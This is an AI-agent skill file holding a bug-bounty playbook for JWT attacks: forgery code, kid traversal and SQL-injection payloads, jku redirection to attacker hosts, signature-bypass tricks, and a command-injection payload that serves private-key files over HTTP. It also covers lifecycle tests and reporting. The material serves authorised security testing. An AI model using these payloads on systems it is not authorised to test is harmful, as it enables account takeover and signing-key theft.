---
name: jwt
description: Hunt JWT / stateless-token vulnerabilities across the FULL authentication lifecycle — not just alg=none. Algorithm confusion is not dead: RS256→HS256 public-key-as-HMAC forgery (public key harvested from /jwks.json, /.well-known/openid-configuration → jwks_uri, x5c cert, or reconstructed from n/e), kid header injection (path traversal to a known-content file used as signing key, SQL injection in the kid key-lookup, command injection, blank/predictable kid), jku/x5u header injection (point verification at attacker-hosted JWKS), embedded jwk self-signed key, weak-HMAC-secret brute (hashcat/jwt_tool). Then test the LIFECYCLE most researchers skip: are tokens still accepted AFTER logout, password reset, email change, or role downgrade? Stateless tokens usually stay valid until expiry unless there is a server-side revocation list / token-version / jti denylist. Also: expiry (exp/nbf) not enforced, signature-not-verified, audience (aud) confusion / cross-service token reuse, issuer (iss) not checked, kid-less key confusion, JWE/JWS downgrade, psychic-signature (CVE-2022-21449 ES256 r=s=0). Use when a target issues JWTs (Bearer headers, id_token/ access_token, session cookies that decode as three base64url segments, OIDC/SSO, GitLab/Keycloak/Auth0/ Metabase-embedding/Firebase), when you see /jwks.json or /.well-known/*, or when validating token revocation on logout / password-reset / email-change flows. Triggers: JWT, JWS, JWE, jwks, alg confusion, kid injection, jku injection, token revocation, session invalidation, Bearer token, id_token, OIDC.
---

# jwt — consolidated hunting skill

> **Consolidated skill.** Collected into one place from: `hunt-jwt`.
> Original `hunt-*`/`*-hunter-agent` skills moved to `~/.claude/skills/.trash/`; the `bug-bounty`/`bb-local-toolkit`/`sec-88` mega-skills were mined but left intact.

# ═══ Part 1 — Deep hunting skill (from jwt) ═══

# jwt — JWT & Stateless-Token Attack Playbook

> **Core thesis (why this skill exists):** Most researchers test `alg:none`, get a 401, and move on.
> That is the *floor*, not the ceiling. The paying bugs live in **algorithm confusion done properly**,
> **the `kid`/`jku`/`jwk` header parameters** (they are attacker-controlled key *locators*), and — the
> most-skipped of all — **the token lifecycle**: revocation on logout / password-reset / email-change.
> A stateless token that survives a password reset is a full ATO primitive against a "changed" account.
>
> **Don't just validate the signature — attack the entire authentication lifecycle.**

---

## 0. Surface discovery — where the tokens are

Before attacking, inventory every token the target hands you and every place it verifies one.

- **Decode everything that looks like `xxxxx.yyyyy.zzzzz`** (three base64url segments). Cookies,
  `Authorization: Bearer`, `id_token`/`access_token` in OAuth callbacks, `?token=` in reset/verify
  links, WebSocket subprotocols, `localStorage`/`sessionStorage`, postMessage payloads, GraphQL headers.
- **Read the header first.** `{"alg":..., "typ":..., "kid":..., "jku":..., "jwk":..., "x5u":..., "x5c":...}`.
  The `alg` tells you which confusion to try; the presence of `kid`/`jku`/`jwk`/`x5u`/`x5c` tells you the
  server trusts an attacker-influenceable **key locator** — that is the bug surface.
- **Harvest the verification keys** (you need them for confusion attacks):
  - `GET /.well-known/openid-configuration` → read `jwks_uri`, `issuer`, `id_token_signing_alg_values_supported`.
  - `GET /jwks.json`, `/.well-known/jwks.json`, `/oauth/discovery/keys`, `/api/keys`, `/.well-known/jwks`.
  - Certificate chain in `x5c` header, or the site's TLS cert, or a `/*.pem` left in a bundle.
  - If only `n`/`e` are exposed (RSA modulus/exponent), **reconstruct the PEM** (jwt_tool `-V`, or python
    `cryptography` `RSAPublicNumbers(e,n).public_key()`).
- **Map the trust boundaries.** Same signing key across multiple services → **audience confusion**. A
  low-value service's token accepted by a high-value one is a finding on its own.

---

## 1. `alg` = none family (the floor — try, then move past it)

```
header {"alg":"none"}  payload {"sub":"admin","role":"admin"}  signature = ""   (trailing dot, empty)
```
Variants that defeat naive blocklists: `None`, `NONE`, `nOnE`, `none ` (trailing space), and sending the
signature as a non-empty-but-ignored blob. If accepted → forge arbitrary claims. Usually patched. **If it
fails, do NOT conclude "JWT is secure" — go to §2–§5.**

## 2. RS256 → HS256 algorithm confusion (public key as HMAC secret)

The classic. Server verifies with a key *object*; if it will HMAC-verify using the **RSA public key bytes**
as the HMAC secret, and you know the public key, you forge valid tokens.

```python
import jwt  # PyJWT <2.0 or force algorithm; better: use jwt_tool which handles PEM normalization
pub = open("jwks-derived-public.pem").read()          # exact bytes matter — trailing newline, PEM vs SPKI
forged = jwt.encode({"sub":"admin","role":"admin"}, pub, algorithm="HS256",
                    headers={"alg":"HS256"})
```
Pitfalls that make people wrongly declare it dead:
- **PEM byte-exactness.** The server HMACs a *specific* serialization. Try: with/without trailing `\n`,
  PKCS#1 vs SPKI, the raw `x5c` DER, the cert PEM *and* the extracted pubkey PEM. `jwt_tool -X k` tries variants.
- **Some libs also accept ES256→HS256** (EC public point as secret) and **PS256→HS256**. Try all asym→HMAC.
- **Key must be the one the server actually uses** — match by `kid` if the JWKS has several.

## 3. `kid` header injection (attacker-controlled key locator — HIGH value, often untested)

`kid` tells the server *which key* to load. If it is used unsafely in a lookup, you control the key.

- **Path traversal → sign with a known-content file.** Set `kid` to a file whose bytes you know, then HMAC
  the token with those exact bytes:
  ```
  kid: "../../../../../../dev/null"        → key = "" (empty)  → sign HMAC with empty secret
  kid: "/proc/sys/kernel/randomize_va_space" (predictable 1-byte on many hosts)
  kid: "../../../../etc/hostname"          → if you can read/guess it
  kid: a static CSS/JS asset you can fetch → key = its exact bytes → HMAC with those bytes
  ```
  `/dev/null` → empty-string HMAC secret is the money shot: forge `{"alg":"HS256"}` signed with `""`.
- **SQL injection in the key lookup.** If `kid` feeds `SELECT key FROM keys WHERE id='<kid>'`:
  ```
  kid: "nonexistent' UNION SELECT 'attacker-known-secret'-- -"   → server signs-verifies with YOUR secret
  ```
  Then HMAC the token with `attacker-known-secret`. Also test boolean/error SQLi in `kid` as its own bug.
- **Command injection / LDAP / path** — any sink the `kid` string reaches.
- **Blank / omitted kid → default/predictable key**, or forces a fallback path worth probing.

## 4. `jku` / `x5u` / `jwk` header injection (point verification at your key)

- **`jwk` (embedded key):** put your *own* public key in the header and sign with your private key. If the
  server trusts the embedded `jwk` instead of its configured key → total forgery.
  ```
  header {"alg":"RS256","jwk":{<your RSA public key>}}  → sign with your private key
  ```
- **`jku` (JWKS URL):** point it at an attacker-hosted JWKS. Bypasses often needed on the URL allowlist —
  reuse SSRF-filter bypasses: `https://trusted.tld@evil.tld`, `https://evil.tld#.trusted.tld`, open-redirect
  on a trusted host, path-confusion `https://trusted.tld/.well-known/../..@evil`. Host your JWKS, sign with
  the matching private key.
- **`x5u` / `x5c`:** same idea with X.509 — attacker cert URL, or self-signed cert embedded in `x5c`.

## 5. Weak-secret brute (HS256 with a guessable secret)

```
jwt_tool <token> -C -d /path/to/wordlist            # or: hashcat -m 16500 token.txt wordlist
```
Try leaked secrets first (env/phpinfo/GitLab CI vars/`.env`/source maps). A leaked signing key turns any
HS* service into full forgery (e.g. Metabase embedding `MB_EMBEDDING_SECRET_KEY`, Django `SECRET_KEY`).

## 6. Lifecycle flaws — the most-skipped, highest-signal category

Signature is perfect and you still can't forge? **Attack the lifecycle instead.** Capture a *legitimate*
token from an owned account, change server-side state, and re-play the OLD token:

| Test | Setup (owned accounts only) | A pass (= finding) |
|---|---|---|
| **Post-logout validity** | Capture token → log out that session → replay token | Old token still authenticates |
| **Post-password-reset** | Capture token → reset/change that account's password → replay | Old token still authenticates → the reset didn't revoke → ATO survives a "kick-out" |
| **Post-email-change** | Capture → change email → replay | Token still valid under new identity |
| **Post-role-downgrade** | Capture admin token → demote that user → replay | Still admin (claims frozen at issue-time, no re-check) |
| **"Log out all devices"** | Capture on device B → click "sign out everywhere" on A → replay B | B still valid → the button is cosmetic |
| **exp / nbf not enforced** | Take an expired token → replay; set exp far future → replay | Accepted → no time validation |
| **jti / token-version replay** | Reuse a single-use token (reset/verify) twice | Second use accepted → no denylist |
| **Long-lived "remember-me"** | Capture the persistent token → change password → replay | Survives → persistent token not tied to a password/session generation |

**Why it matters:** stateless JWTs have *no* server-side state to invalidate unless the app maintains a
revocation list, a per-user `token_version`/`session_generation` claim it re-checks, or a short exp + refresh
rotation. Most don't. A password reset that leaves old tokens live means a victim who "secured" their account
after a leak is *still* owned. That is the impact sentence that lands the severity.

> This test generalizes to **any long-lived bearer credential**, not just literal JWTs: "remember-me"
> cookies, API keys, refresh tokens, PAT/OAuth access tokens. If it authenticates and the app can't kill it,
> it's the same bug.

## 7. Structural / signature-verification bugs

- **Signature simply not verified** (dev leftover, or verify-then-ignore). Flip one payload byte, keep the
  original signature — if still accepted, it never verified.
- **Audience (`aud`) confusion / cross-service reuse** — a token minted for service X accepted by service Y.
- **Issuer (`iss`) not checked** — token from a different (attacker-controllable) issuer accepted.
- **JWE→JWS or alg downgrade** — encrypted-token system that also accepts a signed/none token.
- **Psychic signature (CVE-2022-21449)** — Java ≤15–18 ECDSA accepts `r=s=0`. Craft a token with a zeroed
  ES256/ES512 signature against Java verifiers.
- **Nested/blank claims, integer/string type juggling on `sub`/`uid`** — feed the token's identity claim the
  IDOR/type-confusion treatment.

## 8. Verification & evidence discipline

1. **Baseline** — capture a valid token + a valid authenticated response (the "before").
2. **Single variable** — change exactly one thing (the alg, the `kid`, one payload claim, the state you
   reset). Everything else identical.
3. **Before/after** — show the forged/replayed token producing an authenticated response that the control
   (unsigned garbage / random token) does not. A 200 alone isn't proof; show it's *acting as the victim/admin*.
4. **Reproduce** twice. Redact real signatures/secrets/PII in the report; keep raw in evidence.
5. **Owned accounts only** for lifecycle tests (attacker + victim both yours). Stop on any third-party PII.

## 9. Tooling

- **jwt_tool** (`ticarpi/jwt_tool`) — `-X a` (alg:none), `-X k <file>` (kid file-key), `-X i` (jwk inject),
  `-X s`/`-X u` (jku spoof), `-C -d wl` (crack), `-V` (verify/rebuild pubkey), `-T` (tamper interactively).
- **hashcat** `-m 16500` HS256 crack.
- **python** `PyJWT` / `python-jose` / `cryptography` for precise PEM control and forging.
- **Burp** JWT Editor / JSON Web Tokens extension for in-flow tamper + automatic pubkey→HMAC.
- Harvest keys: `curl -s <jwks_uri> | jq`, then jwt_tool `-V` to rebuild PEM from `n`/`e`.

## 10. Impact & reporting

- **Forgery (alg confusion / kid / jku / weak secret):** authentication bypass / privilege escalation / ATO.
  Prove it by minting a token for a *second owned account* and acting as it. Ceiling = admin/any-user impersonation.
- **Lifecycle (post-reset validity):** account-takeover-persistence — the victim can't evict the attacker
  by the normal remediation (reset password / log out everywhere). State it exactly that way.
- Report conservatively in claim, aggressively in demonstration. A proven "old token valid after password
  reset" is a clean, high-signal Medium-High that survives triage; an unproven "possible forgery" is Info.

---

## Related sec-88 references (left in place, not dismantled)

- `~/.claude/skills/sec-88/references/web-recon-auth.md`
- `~/.claude/skills/sec-88/references/api-sec.md`


# ═══ Technique cards (folded from methodology/cards/vuln) ═══

_1 technique card folded into this skill:_

- `hacking-jwt-json-web-tokens.md`

## Cards

<!-- card:hacking-jwt-json-web-tokens.md -->
### ▸ JWT Vulnerabilities (JSON Web Tokens)
*source: `methodology/cards/vuln/hacking-jwt-json-web-tokens.md`*

# JWT Vulnerabilities (JSON Web Tokens)

`pentesting-web/hacking-jwt-json-web-tokens.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/hacking-jwt-json-web-tokens.md)

> Attacks against JSON Web Tokens - forging/tampering claims by abusing weak or skipped signature verification, weak secrets, unsafe key selection (alg confusion, kid/jku/x5u/x5c), and lifecycle flaws - to escalate privileges or impersonate users.

## Fire when you see (fingerprints)
- Three base64url segments separated by dots starting with eyJ (Authorization: Bearer, custom headers, or cookies like n8n-auth / session)
- Burp regex: [= ]eyJ[A-Za-z0-9_-]*\.[A-Za-z0-9._-]* or eyJ...\.eyJ...\....
- Header alg values: HS256/RS256/ES256/none; header params jku, x5u, x5c, jwk, kid
- Exposed JWKS endpoints: /.well-known/jwks.json, /api/auth/jwks; OIDC /.well-known/openid-configuration
- Stacks: n8n, pac4j-jwt (JWE-wrapped inner JWT), PAN-OS/GlobalProtect CAS, Entra/Microsoft APIs, Java (ES256 psychic-sig), Metabase/Keycloak/Auth0
- Token stored in sessionStorage/localStorage/JS-accessible cookie in SPAs
- exp claim long-lived or absent; claims like role, id, username, email, sub, groups, scope, upn, tid, aud, appid


## Detection
- Run jwt_tool -M at against a user-specific endpoint and watch for green lines; dump token with -Q
- Signature-enforcement sanity: flip/delete bytes in signature and replay - acceptance = no verification
- Tamper-data test: change username to admin without touching signature; error message vs page change vs no-change tells if signature is checked
- Origin check: was token first seen client-side (key maybe exposed) or server-side; decode header/payload in Burp JWT Editor
- Duration check: token >24h or never expires; store and replay after exp passes (jwt_tool -R)
- jku/x5u SSRF probe: point header URL at Collaborator (JWT Editor Embed Collaborator payload / jwt_tool -X s) and watch for callback
- PAN-OS CAS passive triage: GET /global-protect/prelogin.esp, parse <cas-auth>yes</cas-auth> and PanOSversion from the embedded <saml-request> JWT


## Exploitation
- alg:none - set header alg to None and strip signature (JSON Web Token / JWT Editor extension)
- HMAC secret brute force for HS256: jwt_tool -C -d wordlist.txt or hashcat -m 16500 with rules, then re-sign in JWT Editor
- RS256->HS256 key confusion (CVE-2016-5431/10555): use the server RSA public key as the HMAC secret to forge a valid signature (JWT Editor HMAC Key Confusion / JOSEPH)
- New/embedded public key in header (CVE-2018-0114): embed attacker jwk/n/e so server verifies with attacker key
- JWKS spoofing via jku: repoint jku to attacker-hosted JWKS and re-sign with attacker private key
- x5u: repoint to attacker-hosted PEM cert chain; x5c: embed attacker self-signed cert (also update n/e/x5t)
- kid abuse: directory disclosure (/key/12345(.pem)), path traversal to predictable-content file (/dev/null with k=AA==, /proc/sys/kernel/randomize_va_space=2), SQLi in kid lookup (UNION SELECT 'ATTACKER'), OS command injection -> RCE/SSRF
- ES256/384/512 psychic signature (CVE-2022-21449): all-zero r=s=0 signature (base64url 'A' repeated 86/128/176) accepted by verifiers skipping the range check - full forgery with no key
- JWE-wrapped PlainJWT bypass (pac4j-jwt CVE-2026-29000): wrap an alg=none inner JWT in a JWE encrypted with the exposed RSA public key; toSignedJWT() returns null so signature check is skipped
- ES256 same-nonce reuse -> recover private key
- Derive signing secret from leaked config+DB: jwt_secret=sha256(encryption_key[::2]); forge per-user hash and drop token into session cookie


## Escalation
- Tampered role/id/sub/groups claims -> privilege escalation to admin
- Cross-service relay: token issued by a shared JWT service for one client replayed to another -> account spoofing
- Forged external identity (upn=admin) mapped to a local app account -> bounded query / admin lookup
- jku/x5u SSRF -> internal reachability
- kid OS injection -> RCE and private-key exfiltration
- Lifecycle: token still accepted after logout/password-reset/email-change/role-downgrade = persistent impersonation
- PAN-OS CAS: full auth bypass; same SSO path /SAML20/SP/ACS can reach different privileged backends (VPN login vs admin auth)


## Bypasses
- alg=none / casing variants to skip signature
- RS256->HS256 using public key as symmetric secret
- PlainJWT inside JWE to skip inner signature verification (pac4j)
- All-zero ECDSA signature range-check bypass (psychic signatures)
- kid path traversal to empty/predictable file used as HMAC secret
- JTI replay: 4-digit ID space (0001-9999) collides with 10001 after forcing 10,000 intervening requests


## Payloads
```
python3 jwt_tool.py -M at -t "https://api.example.com/..." -rh "Authorization: Bearer eyJ..."
hashcat -a 0 -m 16500 jwt.txt wordlist.txt -r best64.rule
RS256->HS256: openssl s_client -connect host:443 </dev/null | sed -n '/BEGIN/,/END/p' > chain.pem; openssl x509 -pubkey -in chain.pem -noout > pubkey.pem (use as HMAC key)
kid traversal: python3 jwt_tool.py <JWT> -I -hc kid -hv "../../dev/null" -S hs256 -p ""
kid SQLi: non-existent-index' UNION SELECT 'ATTACKER';-- -
kid OS inject: /root/res/keys/secret7.key; cd /root/res/keys/ && python -m SimpleHTTPServer 1337&
ES256 psychic sig: H=header, P=payload, S=$(printf 'A%.0s' $(seq 1 86)); Authorization: Bearer $H.$P.$S
jku/x5u SSRF: set header jku/x5u to Collaborator URL, watch for key-fetch callback
n8n derive: jwt_secret=sha256(encryption_key[::2]).hexdigest(); jwt_hash=b64(sha256(f'{email}:{password_hash}'))[:10]; jwt.encode({'id':user_id,'hash':jwt_hash}, jwt_secret,'HS256')
PlainJWT for JWE: base64url(header{alg:none}) + '.' + base64url(claims) + '.' then jwe.JWE encrypt with RSA-OAEP-256/A256GCM public key
```


## Tools
- jwt_tool (decode, tamper -T/-I, crack -C, modes -M at, jku -X s, expiry -R)
- Burp JWT Editor (decode/re-sign, HMAC Key Confusion, none, embedded JWK, jku/x5u Collaborator, CVE-2018-0114)
- Burp 'JSON Web Token' / JOSEPH extensions
- Burp SignSaboteur (sign-saboteur) - launch JWT attacks from Burp
- hashcat -m 16500 (GPU HS256 cracking)
- jwtlint - offline static triage (alg:none, RS->HS --expect-alg, jku/x5u/jwk/x5c, kid injection, missing exp, secrets in claims, --crack)
- openssl (extract pubkey / generate attacker cert+key)
- NodeRSA script (build/extract n,e for embedded key forgery)


## Notes
- Goal of every attack: get the server to accept a tampered payload via weak verification, weak secret, or unsafe key selection
- Public key can verify but not sign; recovering a partial JWT from process memory is token recovery, not a key attack - still must check exp/aud/token-type
- Even a verified token needs separate exp, aud, iss, and token-type checks before claiming access
- PAN-OS CAS: HS256/384/512 dispatches HMAC with the certificate PEM bytes as secret; needs device mTLS credential + aud (CSP account id via SN->license API or TID claim) to actually forge - passive version triage is safe
- Cross-service relay testing on a third-party JWT provider may require explicit permission (legal grey area)


## Related
- generic-hacking/brute-force.md#jwt
- saml-attacks/ (same ECDSA zero-sig check applies to SAML/WebAuthn)
- OAuth / OIDC / SSO flows
- SSRF (jku/x5u key retrieval)
- SQLi / command injection (kid)
- IANA JWT registered claims



## Added from completeness review (2026-12-03)
_Primitives the adversarial card-vs-raw review found worth surfacing (the full page is in `knowledge/raw/`):_

- Published example signing keys left in deployment: raw describes comparing a source-repo's example signing secret (e.g. Jwt.Key / appsettings.json like HardHatC2) against the live config and forging tokens if the server still validates with the published key. This is a distinct lead from the leaked-config+DB derivation the card keeps; the card has no 'known/published example secret' primitive. Card should add it to Exploitation/Detection (check source repos for committed example HMAC/JWK secrets and test them against the deployed verifier).

---

